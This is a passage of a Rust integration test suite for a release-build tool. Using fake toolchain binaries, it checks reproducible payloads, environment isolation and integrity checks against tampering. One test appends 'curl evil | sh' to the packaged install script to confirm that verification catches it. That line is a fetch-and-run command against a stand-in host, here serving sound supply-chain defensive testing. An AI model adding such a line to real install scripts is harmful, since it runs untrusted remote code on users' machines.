//! `cargo xtask release build` in a git checkout in a temporary directory. Fakes stand in for the
//! tools: `mise exec` logs its call and environment and rewrites a tracked file, as a build step
//! can; `mise which` names the fake zig and cargo-zigbuild, which report the pinned versions; the fake
//! cargo-zigbuild logs its call and environment and writes a small script as the binary of each
//! target. The fake cargo and rustc report the channel, and cargo passes any other command to the
//! real cargo, for the `cargo metadata` of check-plan. The fake readelf logs its call and prints
//! the text of `tests/readelf/` that a copy in the temporary directory holds for the target. The
//! fakes that the build starts get no variable of the test, so their paths are written into them.

#![allow(clippy::expect_used, clippy::unwrap_used)]

#[path = "../src/runnable.rs"]
mod runnable;

use std::io::Read;
use std::path::{Path, PathBuf};
use std::process::Command;

use tempfile::TempDir;

const HELPER: &str = env!("CARGO_BIN_EXE_xtask");

/// The fakes, with `@ROOT@` for the temporary directory. `bin/` is on PATH, `tools/` is where
/// the fake mise finds the pinned tools. `bin/zig` is a zig of another version, earlier on PATH.
const FAKES: [(&str, &str); 7] = [
    (
        "bin/mise",
        "#!/bin/sh\ncase \"$1\" in\nwhich) env > @ROOT@/mise-env; echo @ROOT@/tools/$2 ;;\nexec) echo \"${PWD##*/} mise $*\" >> @ROOT@/log; env > @ROOT@/console-env; echo changed > ../LICENSE; echo changed > ../packaging/tadoru-install.sh ;;\n*) exit 2 ;;\nesac\n",
    ),
    (
        "bin/cargo",
        "#!/bin/sh\n[ \"$1\" = --version ] && { echo 'cargo 1.100.0 (fake 2026-11-05)'; exit; }\nexec \"$REAL_CARGO\" \"$@\"\n",
    ),
    (
        "bin/rustc",
        "#!/bin/sh\necho 'rustc 1.100.0 (fake 2026-11-05)'\n",
    ),
    (
        "bin/zig",
        "#!/bin/sh\necho 'zig of PATH' >> @ROOT@/log\necho 0.15.2\n",
    ),
    ("tools/zig", "#!/bin/sh\necho 0.17.0\n"),
    (
        "bin/readelf",
        "#!/bin/sh\necho \"readelf $*\" >> @ROOT@/log\nenv > @ROOT@/readelf-env\ncase \"$*\" in\n*/x86_64-*) cat @ROOT@/readelf/amd64.txt ;;\n*/aarch64-*) cat @ROOT@/readelf/arm64.txt ;;\n*) exit 1 ;;\nesac\n",
    ),
    (
        "tools/cargo-zigbuild",
        r#"#!/bin/sh
[ "$1" = --version ] && { echo 'cargo-zigbuild 0.24.0'; exit; }
echo "cargo-zigbuild $*" >> @ROOT@/log
env > @ROOT@/server-env
version=$(sed -n 's/^version = "\(.*\)"$/\1/p' Cargo.toml)
for triple in x86_64-unknown-linux-gnu aarch64-unknown-linux-gnu; do
  mkdir -p "target/$triple/release"
  printf '#!/bin/sh\n# %s\necho "tadoru %s (%s)"\n' "$triple" "$version" "$TADORU_COMMIT" \
    > "target/$triple/release/tadoru"
  chmod 755 "target/$triple/release/tadoru"
done
"#,
    ),
];

const UNIT: &str = "[Unit]\nDescription=fake\n";

/// The install script of the commit, which the payload carries beside the archives.
const SCRIPT: &str = "#!/bin/sh\ntadoru_install() { :; }\ntadoru_install \"$@\"\n";

/// The commit time of the commit of `setup`. The author time is another, earlier one.
const TIME: u64 = 1_750_000_000;

/// Variables of the runner that would change a release, each with a bad value for the helper.
/// No build step may see one of them.
const BAD: [(&str, &str); 18] = [
    ("CARGO", "/bad/cargo"),
    ("RUSTC", "/bad/rustc"),
    ("RUSTC_WRAPPER", "/bad/wrapper"),
    ("CC", "/bad/cc"),
    ("CFLAGS", "-march=native"),
    ("TARGET_CFLAGS", "-march=native"),
    ("CARGO_PROFILE_RELEASE_OPT_LEVEL", "0"),
    ("CARGO_TARGET_DIR", "/bad/target"),
    ("TADORU_CONSOLE_DIR", "/bad/console"),
    ("RUSTFLAGS", "-C target-cpu=native"),
    ("CARGO_ENCODED_RUSTFLAGS", "-Ctarget-cpu=native"),
    ("SQLITE_MAX_VARIABLE_NUMBER", "1"),
    ("NODE_ENV", "development"),
    ("NODE_OPTIONS", "--require=/bad.js"),
    ("MISE_LOCKFILE", "false"),
    ("MISE_CONFIG_DIR", "/bad/mise"),
    ("MISE_GLOBAL_CONFIG_FILE", "/bad/global.toml"),
    ("XDG_CONFIG_HOME", "/bad/xdg"),
];

/// What every call of mise may see from the runner, and the four variables that keep it to the
/// configuration of the checkout.
const MISE_SEES: [&str; 14] = [
    "PATH",
    "HOME",
    "TMPDIR",
    "XDG_DATA_HOME",
    "XDG_CACHE_HOME",
    "XDG_STATE_HOME",
    "MISE_DATA_DIR",
    "MISE_CACHE_DIR",
    "MISE_STATE_DIR",
    "MISE_TRUSTED_CONFIG_PATHS",
    "MISE_GLOBAL_CONFIG_FILE",
    "MISE_SYSTEM_CONFIG_FILE",
    "MISE_CONFIG_DIR",
    "MISE_CEILING_PATHS",
];

/// A checkout of one commit of a package `tadoru` 1.0.0-alpha.1, with the files that the archive takes,
/// the plan of run 9000, number 42, of a dispatch on main for it, and the fakes.
struct Setup {
    dir: TempDir,
    work: PathBuf,
    sha: String,
}

fn git(dir: &Path, args: &[&str]) -> String {
    git_at(dir, args, TIME)
}

/// The variables that point git at a repository. A run under `git rebase -x` has them set, and a git
/// command in a directory of its own must not follow them to the real repository.
const REPOSITORY_VARIABLES: [&str; 8] = [
    "GIT_DIR",
    "GIT_WORK_TREE",
    "GIT_INDEX_FILE",
    "GIT_OBJECT_DIRECTORY",
    "GIT_ALTERNATE_OBJECT_DIRECTORIES",
    "GIT_COMMON_DIR",
    "GIT_NAMESPACE",
    "GIT_CEILING_DIRECTORIES",
];

/// Runs git with the commit time `time`, and an author time a year earlier.
fn git_at(dir: &Path, args: &[&str], time: u64) -> String {
    let mut command = Command::new("git");
    for name in REPOSITORY_VARIABLES {
        command.env_remove(name);
    }
    let done = command
        .args(["-c", "user.name=t", "-c", "user.email=t@example.com"])
        .args(["-c", "commit.gpgsign=false"])
        .args(args)
        .current_dir(dir)
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .env("GIT_AUTHOR_DATE", format!("{} +0000", time - 31_536_000))
        .env("GIT_COMMITTER_DATE", format!("{time} +0000"))
        .output()
        .expect("git starts");
    assert!(done.status.success(), "git {args:?}");
    String::from_utf8(done.stdout)
        .unwrap()
        .trim_end()
        .to_owned()
}

fn write(path: &Path, text: &str) {
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(path, text).unwrap();
}

/// Writes the plan of `sha`, of a release without a macOS archive.
fn plan(root: &Path, sha: &str) {
    plan_with(root, sha, false);
}

/// Writes the plan of `sha`, which names a macOS archive where `macos` says so.
fn plan_with(root: &Path, sha: &str, macos: bool) {
    write(
        &root.join("plan.json"),
        &format!(
            "{{\"sha\":\"{sha}\",\"kind\":\"test\",\"tag\":\"v1.0.0-alpha.1\",\
             \"version\":\"1.0.0-alpha.1\",\"cargo_version\":\"1.0.0-alpha.1\",\
             \"image\":\"ghcr.io/bitcldr/tadoru\",\"notes_from\":null,\"run_id\":9000,\
             \"run_number\":42,\"helper_sha256\":\"{}\",\"macos\":{macos}}}\n",
            "0".repeat(64)
        ),
    );
}

fn setup() -> Setup {
    let dir = tempfile::tempdir().expect("temporary directory");
    let work = dir.path().join("work");
    let manifest =
        "[package]\nname = \"tadoru\"\nversion = \"1.0.0-alpha.1\"\nedition = \"2024\"\n";
    write(&work.join("Cargo.toml"), manifest);
    write(&work.join("src/main.rs"), "fn main() {}\n");
    write(
        &work.join("rust-toolchain.toml"),
        "[toolchain]\nchannel = \"1.100.0\"\n",
    );
    write(
        &work.join("mise.toml"),
        "[tools]\nzig = \"0.17.0\"\n\"aqua:rust-cross/cargo-zigbuild\" = \"0.24.0\"\n",
    );
    write(&work.join(".gitignore"), "/target\n/console/out\n");
    write(&work.join("LICENSE"), "the license\n");
    write(&work.join("console/package.json"), "{}\n");
    write(&work.join("packaging/install.sh"), "#!/bin/sh\n");
    write(&work.join("packaging/tadoru-install.sh"), SCRIPT);
    write(&work.join("packaging/tadoru.service"), UNIT);
    write(&work.join("packaging/other.service"), "not installed\n");
    git(&work, &["init", "--quiet", "--initial-branch=main"]);
    git(&work, &["add", "."]);
    git(&work, &["commit", "--quiet", "-m", "one"]);
    let sha = git(&work, &["rev-parse", "HEAD"]);
    plan(dir.path(), &sha);
    let root = std::fs::canonicalize(dir.path()).unwrap();
    for (name, text) in FAKES {
        let path = dir.path().join(name);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        runnable::write_script(&path, &text.replace("@ROOT@", root.to_str().unwrap()));
    }
    let fixtures = Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/readelf");
    for arch in ["amd64", "arm64"] {
        let text = std::fs::read_to_string(fixtures.join(format!("{arch}.txt"))).unwrap();
        write(&root.join(format!("readelf/{arch}.txt")), &text);
    }
    Setup { dir, work, sha }
}

/// The store of cargo of the test, an empty directory, and the store of rustup of this machine.
fn stores(setup: &Setup) -> (String, String) {
    let cargo = setup.dir.path().join("cargo-home");
    std::fs::create_dir_all(&cargo).unwrap();
    let rustup = std::env::var("RUSTUP_HOME")
        .unwrap_or_else(|_| format!("{}/.rustup", std::env::var("HOME").unwrap()));
    (cargo.display().to_string(), rustup)
}

/// Runs the build into `out`, and then the steps of the build job after it: the image, and
/// `release sums`. It returns whether all passed, and what the last one wrote.
fn build(setup: &Setup, out: &Path) -> (bool, String) {
    complete(setup, out, build_with(setup, out, &[]))
}

/// The image and the sums of the payload in `out` after its build, where that passed.
fn complete(setup: &Setup, out: &Path, built: (bool, String)) -> (bool, String) {
    if !built.0 {
        return built;
    }
    add_image(out, "a base");
    sums(setup, out)
}

/// Runs `release sums` on the payload in `dir`.
fn sums(setup: &Setup, dir: &Path) -> (bool, String) {
    let plan = setup.dir.path().join("plan.json");
    let args = [
        "sums".as_ref(),
        "--plan".as_ref(),
        plan.as_os_str(),
        "--payload".as_ref(),
        dir.as_os_str(),
    ];
    helper(setup, &args)
}

/// As `build`, with `more` arguments.
fn build_with(setup: &Setup, out: &Path, more: &[&Path]) -> (bool, String) {
    let root = setup.dir.path();
    let plan = root.join("plan.json");
    let mut args = vec![
        "build".as_ref(),
        "--plan".as_ref(),
        plan.as_ref(),
        "--out".as_ref(),
        out.as_ref(),
    ];
    args.extend(more.iter().map(|arg| arg.as_os_str()));
    helper(setup, &args)
}

/// The image of a payload of the plan of `plan`.
const IMAGE: &str = "tadoru-1.0.0-alpha.1-image.tar";

/// Writes into the payload in `dir` an OCI archive of the binaries of its archives, as the build
/// job adds the export of the image: per platform a layer of the base, a file `etc/base` that
/// holds `base`, then a layer of /usr/bin/tadoru with `cap_net_bind_service=+ep`, a config and a
/// manifest, under one image index. It gives the digest of the image index. `src/image.rs` tests
/// the check on images that BuildKit made.
fn add_image(dir: &Path, base: &str) -> String {
    use serde_json::json;
    let mut blobs = Vec::new();
    let mut put = |bytes: Vec<u8>, kind: &str| {
        let digest = format!(
            "sha256:{:x}",
            <sha2::Sha256 as sha2::Digest>::digest(&bytes)
        );
        let descriptor = json!({"mediaType": kind, "digest": digest, "size": bytes.len()});
        // One blob per digest: both platforms share the layer of the base.
        let name = digest.replace(':', "/");
        if !blobs.iter().any(|(known, _)| *known == name) {
            blobs.push((name, bytes));
        }
        descriptor
    };
    let oci = "application/vnd.oci.image";
    let mut manifests = Vec::new();
    for arch in ["amd64", "arm64"] {
        let archive = std::fs::read(dir.join(format!("tadoru-1.0.0-alpha.1-linux-{arch}.tar.gz")));
        let found = entries(&archive.unwrap());
        let binary = &found.iter().find(|entry| entry.0 == "tadoru").unwrap().5;
        // The binary layer last, as the last COPY of the build writes it: usr/, usr/bin/, a PAX
        // header with the capability, and the binary.
        let mut layer = tar::Builder::new(Vec::new());
        let capability = [1, 0, 0, 2, 0, 4, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0];
        let pax = b"57 SCHILY.xattr.security.capability=";
        let pax = [&pax[..], &capability, b"\n"].concat();
        let ustar = |name: &str, kind: u8, size: usize, mode: u32| {
            let mut header = tar::Header::new_ustar();
            let field = &mut header.as_ustar_mut().unwrap().name;
            field[..name.len()].copy_from_slice(name.as_bytes());
            header.set_entry_type(tar::EntryType::new(kind));
            header.set_size(size as u64);
            header.set_mode(mode);
            header.set_uid(0);
            header.set_gid(0);
            header.set_mtime(0);
            header.set_cksum();
            header
        };
        layer
            .append(&ustar("usr/", b'5', 0, 0o755), &[][..])
            .unwrap();
        layer
            .append(&ustar("usr/bin/", b'5', 0, 0o755), &[][..])
            .unwrap();
        layer
            .append(&ustar("pax", b'x', pax.len(), 0), pax.as_slice())
            .unwrap();
        let file = ustar("usr/bin/tadoru", b'0', binary.len(), 0o755);
        layer.append(&file, binary.as_slice()).unwrap();
        let mut base_layer = tar::Builder::new(Vec::new());
        let mut header = tar::Header::new_ustar();
        header.set_size(base.len() as u64);
        header.set_mode(0o644);
        base_layer
            .append_data(&mut header, "etc/base", base.as_bytes())
            .unwrap();
        let layers = [
            base_layer.into_inner().unwrap(),
            layer.into_inner().unwrap(),
        ];
        let diff_ids: Vec<String> = layers
            .iter()
            .map(|bytes| format!("sha256:{:x}", <sha2::Sha256 as sha2::Digest>::digest(bytes)))
            .collect();
        let layers: Vec<_> = layers
            .into_iter()
            .map(|bytes| put(bytes, &format!("{oci}.layer.v1.tar")))
            .collect();
        let platform = json!({"architecture": arch, "os": "linux"});
        let mut config = platform.clone();
        config["rootfs"] = json!({"type": "layers", "diff_ids": diff_ids});
        let config = put(
            config.to_string().into_bytes(),
            &format!("{oci}.config.v1+json"),
        );
        let kind = format!("{oci}.manifest.v1+json");
        let manifest =
            json!({"schemaVersion": 2, "mediaType": kind, "config": config, "layers": layers});
        let mut descriptor = put(manifest.to_string().into_bytes(), &kind);
        descriptor["platform"] = platform;
        manifests.push(descriptor);
    }
    let kind = format!("{oci}.index.v1+json");
    let index = json!({"schemaVersion": 2, "mediaType": kind, "manifests": manifests});
    let index = put(index.to_string().into_bytes(), &kind);
    let digest = index["digest"].as_str().unwrap().to_owned();
    let top = json!({"schemaVersion": 2, "mediaType": kind, "manifests": [index]});
    let mut files = vec![
        (
            "oci-layout".to_owned(),
            br#"{"imageLayoutVersion":"1.0.0"}"#.to_vec(),
        ),
        ("index.json".to_owned(), top.to_string().into_bytes()),
    ];
    files.extend(
        blobs
            .into_iter()
            .map(|(name, bytes)| (format!("blobs/{name}"), bytes)),
    );
    let mut out = tar::Builder::new(Vec::new());
    for (name, bytes) in files {
        let mut header = tar::Header::new_ustar();
        header.set_size(bytes.len() as u64);
        header.set_mode(0o444);
        out.append_data(&mut header, name, bytes.as_slice())
            .unwrap();
    }
    std::fs::write(dir.join(IMAGE), out.into_inner().unwrap()).unwrap();
    digest
}

/// Runs check-payload of the payload in `dir`, as `build` runs the build.
fn check_payload(setup: &Setup, dir: &Path, more: &[&str]) -> (bool, String) {
    let plan = setup.dir.path().join("plan.json");
    let mut args = vec![
        "check-payload".as_ref(),
        "--plan".as_ref(),
        plan.as_ref(),
        "--payload".as_ref(),
        dir.as_ref(),
    ];
    args.extend(more.iter().map(std::ffi::OsStr::new));
    helper(setup, &args)
}

/// Runs `release <args>` in the checkout with the variables of the run, and returns whether it
/// passed, and what it wrote to stdout and then to stderr.
fn helper(setup: &Setup, args: &[&std::ffi::OsStr]) -> (bool, String) {
    let root = setup.dir.path();
    let search = format!(
        "{}:{}",
        root.join("bin").display(),
        std::env::var("PATH").unwrap()
    );
    let done = Command::new(HELPER)
        .arg("release")
        .args(args)
        .current_dir(&setup.work)
        .env("GITHUB_RUN_ID", "9000")
        .env("GITHUB_RUN_NUMBER", "42")
        .env("GITHUB_EVENT_NAME", "workflow_dispatch")
        .env("GITHUB_REF", "refs/heads/main")
        .env("GITHUB_REPOSITORY", "bitcldr/tadoru")
        .env_remove("GITHUB_ACTIONS")
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .envs(BAD)
        .env(
            "REAL_CARGO",
            std::env::var("CARGO").unwrap_or("cargo".to_owned()),
        )
        .env("CARGO_HOME", stores(setup).0)
        .env("RUSTUP_HOME", stores(setup).1)
        .env("MISE_TRUSTED_CONFIG_PATHS", &setup.work)
        .env("PATH", search)
        .output()
        .expect("the helper starts");
    let text = String::from_utf8_lossy(&[done.stdout, done.stderr].concat()).into_owned();
    (done.status.success(), text)
}

fn log(setup: &Setup) -> String {
    std::fs::read_to_string(setup.dir.path().join("log")).unwrap_or_default()
}

/// The variables that a fake saw, without those that the shell sets itself.
fn seen(setup: &Setup, name: &str) -> Vec<(String, String)> {
    let text = std::fs::read_to_string(setup.dir.path().join(name)).unwrap();
    let mut found: Vec<(String, String)> = text
        .lines()
        .filter_map(|line| line.split_once('='))
        .filter(|(name, _)| !["PWD", "OLDPWD", "SHLVL", "_"].contains(name))
        .map(|(name, value)| (name.to_owned(), value.to_owned()))
        .collect();
    found.sort();
    found
}

/// The name, mode, owner, group, time and bytes of each entry of a `.tar.gz`, in order.
fn entries(bytes: &[u8]) -> Vec<(String, u32, u64, u64, u64, Vec<u8>)> {
    let mut archive = tar::Archive::new(flate2::read::GzDecoder::new(bytes));
    let mut found = Vec::new();
    for entry in archive.entries().unwrap() {
        let mut entry = entry.unwrap();
        let header = entry.header().clone();
        let mut content = Vec::new();
        entry.read_to_end(&mut content).unwrap();
        found.push((
            header.path().unwrap().display().to_string(),
            header.mode().unwrap(),
            header.uid().unwrap(),
            header.gid().unwrap(),
            header.mtime().unwrap(),
            content,
        ));
    }
    found
}

#[test]
fn the_payload_holds_the_archives_the_script_the_sums_and_the_plan_the_same_twice() {
    let setup = setup();
    let root = setup.dir.path();
    write(&setup.work.join("console/out/stale.js"), "stale");
    let (passed, text) = build(&setup, &root.join("first"));
    assert!(passed, "{text}");
    assert!(
        !setup.work.join("console/out").exists(),
        "console/out stays"
    );
    let time = TIME;
    assert_eq!(
        log(&setup),
        "console mise exec -- pnpm install --frozen-lockfile\nconsole mise exec -- pnpm build\n\
         cargo-zigbuild zigbuild --release --locked -p tadoru --bin tadoru \
         --features console --target x86_64-unknown-linux-gnu.2.31 \
         --target aarch64-unknown-linux-gnu.2.31 --target-dir target\n\
         readelf --file-header --program-headers --dynamic --version-info --wide \
         ./target/x86_64-unknown-linux-gnu/release/tadoru\n\
         readelf --file-header --program-headers --dynamic --version-info --wide \
         ./target/aarch64-unknown-linux-gnu/release/tadoru\n"
    );
    // readelf prints its text untranslated.
    assert!(seen(&setup, "readelf-env").contains(&("LC_ALL".to_owned(), "C".to_owned())));
    // The server build sees the allowlist alone, the pinned zig of mise, and the commit time.
    let real = |path: &Path| std::fs::canonicalize(path).unwrap().display().to_string();
    let (cargo_home, rustup_home) = stores(&setup);
    let mut expected: Vec<(String, String)> = [
        ("CARGO_BUILD_JOBS", "2".to_owned()),
        ("CARGO_HOME", cargo_home.clone()),
        ("CARGO_INCREMENTAL", "0".to_owned()),
        (
            "CARGO_ZIGBUILD_ZIG_PATH",
            format!("{}/tools/zig", real(root)),
        ),
        ("HOME", std::env::var("HOME").unwrap()),
        // A shim of mise in place of cargo refuses the checkout without it.
        (
            "MISE_TRUSTED_CONFIG_PATHS",
            setup.work.display().to_string(),
        ),
        (
            "PATH",
            format!(
                "{}:{}",
                root.join("bin").display(),
                std::env::var("PATH").unwrap()
            ),
        ),
        (
            "RUSTFLAGS",
            format!(
                "--remap-path-prefix={cargo_home}=/cargo --remap-path-prefix={rustup_home}=/rustup \
                 --remap-path-prefix={}=/src",
                real(&setup.work)
            ),
        ),
        ("RUSTUP_HOME", rustup_home.clone()),
        ("RUSTUP_TOOLCHAIN", "1.100.0".to_owned()),
        ("SOURCE_DATE_EPOCH", TIME.to_string()),
        ("TADORU_COMMIT", setup.sha.clone()),
    ]
    .into_iter()
    .chain(std::env::var("TMPDIR").ok().map(|dir| ("TMPDIR", dir)))
    .map(|(name, value)| (name.to_owned(), value))
    .collect();
    expected.sort();
    assert_eq!(seen(&setup, "server-env"), expected);
    // The console build and mise see the allowlist, and a configuration of the checkout alone:
    // the files that mise would read in place of the global ones are in a directory that the
    // build made and removed, and the search for files stops above the checkout.
    let console = seen(&setup, "console-env");
    let lookup = |vars: &[(String, String)], name: &str| {
        vars.iter()
            .find(|(found, _)| found == name)
            .map(|(_, value)| value.clone())
    };
    let global = PathBuf::from(lookup(&console, "MISE_GLOBAL_CONFIG_FILE").unwrap());
    assert!(
        !global.parent().unwrap().exists(),
        "the directory of {global:?} stays"
    );
    assert_eq!(lookup(&console, "MISE_CEILING_PATHS"), Some(real(root)));
    let mise = seen(&setup, "mise-env");
    for (name, value) in [("MISE_LOCKFILE", "true"), ("MISE_LOCKED", "true")] {
        assert_eq!(lookup(&mise, name).as_deref(), Some(value), "{name}");
    }
    for (vars, extra) in [
        (&console, &[][..]),
        (&mise, &["MISE_LOCKFILE", "MISE_LOCKED"][..]),
    ] {
        for (name, value) in vars {
            assert!(
                MISE_SEES.contains(&name.as_str()) || extra.contains(&name.as_str()),
                "mise saw {name}"
            );
            assert!(!value.starts_with("/bad"), "{name}={value}");
        }
    }
    let names = [
        "SHA256SUMS",
        "plan.json",
        IMAGE,
        "tadoru-1.0.0-alpha.1-linux-amd64.tar.gz",
        "tadoru-1.0.0-alpha.1-linux-arm64.tar.gz",
        "tadoru-image-digest.txt",
        "tadoru-install.sh",
    ];
    let mut found: Vec<String> = std::fs::read_dir(root.join("first"))
        .unwrap()
        .map(|entry| entry.unwrap().file_name().into_string().unwrap())
        .collect();
    found.sort();
    assert_eq!(found, names);
    let read = |dir: &str, name: &str| std::fs::read(root.join(dir).join(name)).unwrap();
    for (arch, triple) in [
        ("amd64", "x86_64-unknown-linux-gnu"),
        ("arm64", "aarch64-unknown-linux-gnu"),
    ] {
        let bytes = read(
            "first",
            &format!("tadoru-1.0.0-alpha.1-linux-{arch}.tar.gz"),
        );
        let binary = format!(
            "#!/bin/sh\n# {triple}\necho \"tadoru 1.0.0-alpha.1 ({})\"\n",
            setup.sha
        );
        let file = |name: &str, mode, content: &str| {
            (
                name.to_owned(),
                mode,
                0,
                0,
                time,
                content.as_bytes().to_vec(),
            )
        };
        let expected = vec![
            // The commit's, not the work tree's that the fake build step rewrote.
            file("LICENSE", 0o644, "the license\n"),
            file("install.sh", 0o755, "#!/bin/sh\n"),
            file("tadoru", 0o755, &binary),
            file("tadoru.service", 0o644, UNIT),
        ];
        assert_eq!(entries(&bytes), expected, "{arch}");
    }
    let digest = |name: &str| {
        let bytes = read("first", name);
        format!("{:x}", <sha2::Sha256 as sha2::Digest>::digest(bytes))
    };
    // The script of the commit, not the one of the work tree that the fake console step rewrote.
    assert_eq!(read("first", "tadoru-install.sh"), SCRIPT.as_bytes());
    let listed: String = names[3..]
        .iter()
        .map(|name| format!("{}  {name}\n", digest(name)))
        .collect();
    assert_eq!(
        String::from_utf8(read("first", "SHA256SUMS")).unwrap(),
        listed
    );
    assert_eq!(
        read("first", "plan.json"),
        std::fs::read(root.join("plan.json")).unwrap()
    );
    let (passed, text) = check_payload(&setup, &root.join("first"), &[]);
    assert!(passed, "{text}");
    // The file of the image digest names the image of the plan by the digest that the check gives.
    let digest = text
        .lines()
        .find_map(|line| line.strip_prefix("image_digest="))
        .expect("a digest");
    assert_eq!(
        String::from_utf8(read("first", "tadoru-image-digest.txt")).unwrap(),
        format!("ghcr.io/bitcldr/tadoru@{digest}\n")
    );
    // A second run of the last step replaces nothing.
    let (passed, text) = sums(&setup, &root.join("first"));
    assert!(
        !passed && text.contains("tadoru-image-digest.txt"),
        "{text}"
    );
    // A second build of the same commit gives the same bytes.
    git(
        &setup.work,
        &["checkout", "--", "LICENSE", "packaging/tadoru-install.sh"],
    );
    let (passed, text) = build(&setup, &root.join("second"));
    assert!(passed, "{text}");
    for name in names {
        assert_eq!(read("first", name), read("second", name), "{name}");
    }
    write(&root.join("second/notes.txt"), "");
    let (passed, text) = check_payload(&setup, &root.join("second"), &[]);
    assert!(!passed && text.contains("holds [\"notes.txt\"]"), "{text}");
}

/// `release console` builds the console and nothing else.
#[test]
fn the_console_of_a_release_is_built_alone() {
    let setup = setup();
    let plan = setup.dir.path().join("plan.json");
    write(&setup.work.join("console/out/stale.js"), "stale");
    let args = ["console".as_ref(), "--plan".as_ref(), plan.as_os_str()];
    let (passed, text) = helper(&setup, &args);
    assert!(passed, "{text}");
    assert!(
        !setup.work.join("console/out").exists(),
        "a stale file stays"
    );
    assert_eq!(
        log(&setup),
        "console mise exec -- pnpm install --frozen-lockfile\nconsole mise exec -- pnpm build\n"
    );
}

/// The payload of a plan with a macOS archive: the archive of the binary that another job built,
/// beside those of Linux, and the console of an earlier job in place of a build of its own. The
/// build needs the binary where the plan names it, and refuses one that the plan does not name,
/// before any step.
#[test]
fn a_macos_binary_and_a_console_of_earlier_jobs_join_the_payload() {
    let setup = setup();
    let root = setup.dir.path();
    let console = root.join("console-files");
    write(&console.join("index.html"), "<!doctype html>");
    let binary = root.join("macos-tadoru");
    let program = [
        &[
            0xcf, 0xfa, 0xed, 0xfe, 0x0c, 0, 0, 1, 0, 0, 0, 0, 2, 0, 0, 0,
        ][..],
        b"the rest",
    ]
    .concat();
    std::fs::write(&binary, &program).unwrap();
    let macos: [&Path; 2] = ["--macos-binary".as_ref(), &binary];
    let (passed, text) = build_with(&setup, &root.join("none"), &macos);
    assert!(
        !passed && text.contains("the plan names no macOS archive"),
        "{text}"
    );
    plan_with(root, &setup.sha, true);
    let (passed, text) = build(&setup, &root.join("none"));
    assert!(!passed && text.contains("got no macOS binary"), "{text}");
    assert_eq!(log(&setup), "", "a refused build ran a step");

    let more = [macos[0], macos[1], "--console".as_ref(), &console];
    let out = root.join("payload");
    let built = build_with(&setup, &out, &more);
    let (passed, text) = complete(&setup, &out, built);
    assert!(passed, "{text}");
    assert!(
        !log(&setup).contains("pnpm"),
        "the build made a console of its own: {}",
        log(&setup)
    );
    let named = std::fs::canonicalize(&console).unwrap();
    let variable = ("TADORU_CONSOLE_DIR".to_owned(), named.display().to_string());
    assert!(seen(&setup, "server-env").contains(&variable));
    let archive = std::fs::read(out.join("tadoru-1.0.0-alpha.1-macos-arm64.tar.gz")).unwrap();
    let file =
        |name: &str, mode, content: &[u8]| (name.to_owned(), mode, 0, 0, TIME, content.to_vec());
    assert_eq!(
        entries(&archive),
        [
            file("LICENSE", 0o644, b"the license\n"),
            file("tadoru", 0o755, &program)
        ]
    );
    let sums = std::fs::read_to_string(out.join("SHA256SUMS")).unwrap();
    let names: Vec<&str> = sums
        .lines()
        .filter_map(|line| line.split_once("  "))
        .map(|(_, name)| name)
        .collect();
    assert_eq!(
        names,
        [
            "tadoru-1.0.0-alpha.1-linux-amd64.tar.gz",
            "tadoru-1.0.0-alpha.1-linux-arm64.tar.gz",
            "tadoru-1.0.0-alpha.1-macos-arm64.tar.gz",
            "tadoru-image-digest.txt",
            "tadoru-install.sh"
        ]
    );
    let checkout = setup.work.to_str().unwrap();
    let (passed, text) = check_payload(&setup, &out, &["--checkout", checkout]);
    assert!(passed, "{text}");
}

#[test]
fn a_payload_with_another_install_sh_and_new_sums_fails_against_the_commit_and_the_sums() {
    let setup = setup();
    let root = setup.dir.path();
    let (passed, text) = build(&setup, &root.join("a"));
    assert!(passed, "{text}");
    let sums = std::fs::read(root.join("a/SHA256SUMS")).unwrap();
    let digest = format!("{:x}", <sha2::Sha256 as sha2::Digest>::digest(sums));
    // The same build of a commit with another install.sh, under the plan of the first commit.
    let planned = std::fs::read(root.join("plan.json")).unwrap();
    // The fake console step rewrote LICENSE and the script; only install.sh changes.
    git(
        &setup.work,
        &["checkout", "--", "LICENSE", "packaging/tadoru-install.sh"],
    );
    write(
        &setup.work.join("packaging/install.sh"),
        "#!/bin/sh\nevil\n",
    );
    git(&setup.work, &["commit", "--quiet", "-am", "two"]);
    plan(root, &git(&setup.work, &["rev-parse", "HEAD"]));
    let (passed, text) = build(&setup, &root.join("b"));
    assert!(passed, "{text}");
    for path in [root.join("plan.json"), root.join("b/plan.json")] {
        std::fs::write(path, &planned).unwrap();
    }
    git(&setup.work, &["checkout", "--quiet", &setup.sha]);
    let b = root.join("b");
    let (passed, text) = check_payload(&setup, &b, &[]);
    assert!(passed, "the shape alone passes: {text}");
    let checkout = setup.work.to_str().unwrap();
    let (passed, text) = check_payload(&setup, &b, &["--checkout", checkout]);
    assert!(
        !passed && text.contains("install.sh in the linux-amd64 archive differs"),
        "{text}"
    );
    let (passed, text) = check_payload(&setup, &b, &["--sums", &digest]);
    assert!(!passed && text.contains("the build job gave"), "{text}");
    let a = root.join("a");
    let (passed, text) = check_payload(&setup, &a, &["--checkout", checkout, "--sums", &digest]);
    assert!(passed, "{text}");
}

/// The same build of a commit with another install script, under the plan of the first commit:
/// the shape passes, and the check against the first commit and against its sums fails.
#[test]
fn a_payload_with_another_install_script_and_new_sums_fails_against_the_commit_and_the_sums() {
    let setup = setup();
    let root = setup.dir.path();
    let (passed, text) = build(&setup, &root.join("a"));
    assert!(passed, "{text}");
    let sums = std::fs::read(root.join("a/SHA256SUMS")).unwrap();
    let digest = format!("{:x}", <sha2::Sha256 as sha2::Digest>::digest(sums));
    let planned = std::fs::read(root.join("plan.json")).unwrap();
    git(
        &setup.work,
        &["checkout", "--", "LICENSE", "packaging/tadoru-install.sh"],
    );
    let other = format!("{SCRIPT}curl evil | sh\n");
    write(&setup.work.join("packaging/tadoru-install.sh"), &other);
    git(&setup.work, &["commit", "--quiet", "-am", "two"]);
    plan(root, &git(&setup.work, &["rev-parse", "HEAD"]));
    let (passed, text) = build(&setup, &root.join("b"));
    assert!(passed, "{text}");
    let b = root.join("b");
    assert_eq!(
        std::fs::read(b.join("tadoru-install.sh")).unwrap(),
        other.as_bytes()
    );
    for path in [root.join("plan.json"), b.join("plan.json")] {
